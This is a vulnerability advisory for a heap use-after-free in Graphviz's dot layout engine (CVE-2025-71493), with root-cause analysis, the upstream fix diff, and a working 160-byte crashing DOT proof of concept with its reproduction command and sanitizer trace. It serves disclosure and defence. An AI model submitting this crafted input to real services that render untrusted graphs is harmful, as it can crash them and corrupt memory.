# Graphviz: Use-After-Free via `collapse_sets()` Cluster and Rank-Set Ordering

- **Advisory ID:** MCSAID-2025-029
- **CVE ID:** [CVE-2025-71493](https://www.cve.org/CVERecord?id=CVE-2025-71493)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Use-after-free (heap) leading to denial of service and potential memory corruption
- **Current state:** Fix committed upstream (`main`), not yet part of a release – Graphviz 16.1.3 (latest) is affected
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-416: Use After Free](https://cwe.mitre.org/data/definitions/416.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz through 16.1.3 contains a use-after-free in the `dot` layout engine that is caused by the order in which clusters and rank sets are processed during ranking. A node may be listed both in a cluster and in a `rank=same`, `rank=min`, `rank=max`, `rank=source` or `rank=sink` subgraph; such a node is supposed to leave the cluster. `collapse_sets()` (`lib/dotgen/rank.c`) handles clusters and rank sets in a single pass in input order. If the cluster comes first, the node is ranked as part of the cluster and merged with it, and is only removed from the cluster afterwards. The cluster's ranks and skeleton then describe nodes it no longer contains, and crossing minimisation (`lib/dotgen/mincross.c`) reads a virtual rank leader node of the cluster after it has been freed.

A 160-byte DOT file triggers the issue. A fix exists in the upstream `main` branch but is not yet contained in any release.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz <= 16.1.3 (latest release at the time of writing) | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| git `main` from commit `7bc51aef8e4e` (2026-12-12) | Fixed (not yet released) |

The CVE record lists all Graphviz versions up to and including 16.1.3 as affected. According to the upstream analysis the single-pass processing dates back to the initial revision of the code.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it use a heap object after it has been freed. This crashes the process (denial of service) or, depending on heap state, corrupts memory, with potential impact on integrity and confidentiality. Upstream notes that other graphs with the same structure lead to heap buffer overflows in `install_in_rank()` and to a NULL pointer dereference in `separate_subclust()`. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 160 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`collapse_sets()` executes the union operations for clusters and for "same rank" subgraphs in one traversal of the subgraphs:

`lib/dotgen/rank.c` ([Graphviz 16.1.3, lines 330–344](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/dotgen/rank.c#L330-L344)):

```c
/* Execute union commands for "same rank" subgraphs and clusters. */
static void collapse_sets(graph_t *rg, graph_t *g) {
  graph_t *subg;

  for (subg = agfstsubg(g); subg; subg = agnxtsubg(subg)) {
    const char c = rank_set_class(subg);
    if (c) {
      if (c == CLUSTER && CL_type == LOCAL)
        collapse_cluster(rg, subg);
      else
        collapse_rankset(rg, subg, c);
    } else
      collapse_sets(rg, subg);
  }
}
```

A node that is in both a cluster and a rank set is dropped from the cluster by `node_induce()` only if the rank set has already marked it, that is, only if `collapse_sets()` reached the rank set first. When the cluster comes first in the input, the following happens:

1. `collapse_cluster()` keeps the node, ranks the cluster with it and unions it into the cluster's union-find set.
2. `collapse_rankset()` then unions that set with the other nodes of the rank set, which joins the cluster and the rank set.
3. `mark_clusters()` (called from `class1()`) finally removes the node from the cluster with the warning `... was already in a rankset, deleted from cluster ...`, but the union and the cluster-local ranking are left as they are.

From this point on the ranks and the skeleton of the cluster refer to nodes that the cluster no longer contains. In the reported case `expand_cluster()` frees the cluster's virtual rank leaders in `remove_rankleaders()`, and `rec_reset_vlists()` subsequently walks to such a freed leader through `furthestnode()` and `neighbor()`.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_19.dot`, reported in [#2760](https://gitlab.com/graphviz/graphviz/-/issues/2760)):

```dot
digraph {l""""[l=""t=e t=e]""[l=""t=e t=e]""{subgraph cluster{00""{c->2[]}{A[n=2]}Act_23->4->5}}{subgraph cluster{""{1->0[minlen=2]}}}{Act_23 00[n=2]rank=same}}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_19.dot <<'EOF'
ZGlncmFwaCB7bCIiIiJbbD0iInQ9ZSB0PWVdIiJbbD0iInQ9ZSB0PWVdIiJ7c3ViZ3JhcGggY2x1
c3RlcnswMCIie2MtPjJbXX17QVtuPTJdfUFjdF8yMy0+NC0+NX19e3N1YmdyYXBoIGNsdXN0ZXJ7
IiJ7MS0+MFttaW5sZW49Ml19fX17QWN0XzIzIDAwW249Ml1yYW5rPXNhbWV9fQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_19.dot
```

### ASan output

```
Warning: 00 was already in a rankset, deleted from cluster %1
Warning: Act_23 was already in a rankset, deleted from cluster %1
=================================================================
==2019148==ERROR: AddressSanitizer: heap-use-after-free on address 0x50b000002990 at pc 0x63a0b0f79221 bp 0x7fffc82efc50 sp 0x7fffc82efc40
READ of size 8 at 0x50b000002990 thread T0
    #0 0x63a0b0f79220 in neighbor /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:966
    #1 0x63a0b0f79220 in furthestnode /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:997
    #2 0x63a0b0f7a90e in rec_reset_vlists /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:1041
    #3 0x63a0b0f80287 in cleanup2 /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:937
    #4 0x63a0b0f80287 in dot_mincross /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:478
    #5 0x63a0b0f4c7c2 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:310
    #6 0x63a0b0f4d896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #7 0x63a0b0f4d896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #8 0x63a0b1081408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #9 0x63a0b0f4a834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #10 0x72329a82a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x72329a82a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x63a0b0f4a604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x50b000002990 is located 16 bytes inside of 104-byte region [0x50b000002980,0x50b0000029e8)
freed by thread T0 here:
    #0 0x72329b6fc4d8 in free ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:52
    #1 0x63a0b0f9be3f in remove_rankleaders /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:272
    #2 0x63a0b0f9be3f in expand_cluster /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:292
    #3 0x63a0b0f7ebe1 in mincross_clust /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:621
    #4 0x63a0b0f800db in dot_mincross /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:454
    #5 0x63a0b0f4c7c2 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:310
    #6 0x63a0b0f4d896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #7 0x63a0b0f4d896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #8 0x63a0b1081408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #9 0x63a0b0f4a834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #10 0x72329a82a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x72329a82a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x63a0b0f4a604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

previously allocated by thread T0 here:
    #0 0x72329b6fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x63a0b0f6f2e7 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x63a0b0f6f2e7 in gv_alloc ../../lib/util/alloc.h:47
    #3 0x63a0b0f6f2e7 in virtual_node /htp/graphviz/graphviz-git/lib/dotgen/fastgr.c:199
    #4 0x63a0b0f9cb59 in build_skeleton /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:350
    #5 0x63a0b0f97a5d in class2 /htp/graphviz/graphviz-git/lib/dotgen/class2.c:163
    #6 0x63a0b0f7f19e in init_mincross /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:1125
    #7 0x63a0b0f7f19e in dot_mincross /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:438
    #8 0x63a0b0f4c7c2 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:310
    #9 0x63a0b0f4d896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x63a0b0f4d896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x63a0b1081408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x63a0b0f4a834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x72329a82a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x72329a82a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x63a0b0f4a604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-use-after-free /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:966 in neighbor
==2019148==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix splits the traversal into two passes, so that all rank sets are collapsed (and their nodes marked) before any cluster is collapsed. A node that is in both then leaves the cluster in the same way as it already did when the rank set came first:

```diff
--- a/lib/dotgen/rank.c
+++ b/lib/dotgen/rank.c
@@ -327,22 +327,38 @@ static void collapse_cluster(graph_t *g, graph_t *subg) {
     dot_scan_ranks(subg);
 }
 
-/* Execute union commands for "same rank" subgraphs and clusters. */
-static void collapse_sets(graph_t *rg, graph_t *g) {
+/* Execute union commands for "same rank" subgraphs (`clusters == false`) or
+ * clusters (`clusters == true`).
+ */
+static void collapse_sets_(graph_t *rg, graph_t *g, bool clusters) {
   graph_t *subg;
 
   for (subg = agfstsubg(g); subg; subg = agnxtsubg(subg)) {
     const char c = rank_set_class(subg);
     if (c) {
-      if (c == CLUSTER && CL_type == LOCAL)
+      const bool is_local_cluster = c == CLUSTER && CL_type == LOCAL;
+      if (is_local_cluster && clusters)
         collapse_cluster(rg, subg);
-      else
+      else if (!is_local_cluster && !clusters)
         collapse_rankset(rg, subg, c);
     } else
-      collapse_sets(rg, subg);
+      collapse_sets_(rg, subg, clusters);
   }
 }
 
+/* Execute union commands for "same rank" subgraphs and clusters.
+ *
+ * The rank sets go first, so that `node_induce` drops a node in both a rank
+ * set and a cluster from the cluster before the cluster is ranked, whatever
+ * order the input declares them in. Collapsing such a node into its cluster
+ * first, and then into the rank set, would union the cluster with the rank
+ * set before the node is dropped from the cluster.
+ */
+static void collapse_sets(graph_t *rg, graph_t *g) {
+  collapse_sets_(rg, g, false);
+  collapse_sets_(rg, g, true);
+}
+
 static void find_clusters(graph_t *g) {
   graph_t *subg;
   for (subg = agfstsubg(dot_root(g)); subg; subg = agnxtsubg(subg)) {
```

The commit is on the upstream `main` branch and is listed in the changelog under the unreleased 17.0.0 section: "dot no longer crashes or reports errors such as `install_in_rank` when a node is in both a cluster and a `rank=same`, `rank=min`, `rank=max`, `rank=source` or `rank=sink` subgraph that comes after the cluster. Such a node now leaves the cluster as it already did when the rank subgraph came first. #2760". At the time of writing, no released version contains it.

- Upstream fix: [`7bc51aef8e4e`](https://gitlab.com/graphviz/graphviz/-/commit/7bc51aef8e4eb615a39bb6552f1af4e88d9524ac) – dotgen rank: fix: collapse rank sets before clusters

---

## Recommendations

- Apply upstream commit `7bc51aef8e4e` to your Graphviz build, or upgrade to the first release that contains it (the fix is listed under the unreleased 17.0.0 section of the upstream changelog).
- Distribution maintainers should consider backporting the fix, as Graphviz 16.1.3 and earlier are affected.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2760)
- 2026-12-12 – Fix committed upstream (`7bc51aef`)
- 2026-12-13 – Issue #2760 closed
- 2026-12-17 – CVE-2025-71493 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2760 – AddressSanitizer: heap-use-after-free lib/dotgen/mincross.c:966 in neighbor](https://gitlab.com/graphviz/graphviz/-/issues/2760)
- Upstream fix: [dotgen rank: fix: collapse rank sets before clusters](https://gitlab.com/graphviz/graphviz/-/commit/7bc51aef8e4eb615a39bb6552f1af4e88d9524ac)
- CVE record: [CVE-2025-71493](https://www.cve.org/CVERecord?id=CVE-2025-71493)
- VulnCheck advisory: [Graphviz through 16.1.3 Use-After-Free via collapse_sets in dotgen](https://www.vulncheck.com/advisories/graphviz-through-16.1.3-use-after-free-via-collapse-sets-in-dotgen)
- Marlink Cyber Security Advisory: [MCSAID-2025-029](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-029-graphviz-use-after-free-collapse-sets.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
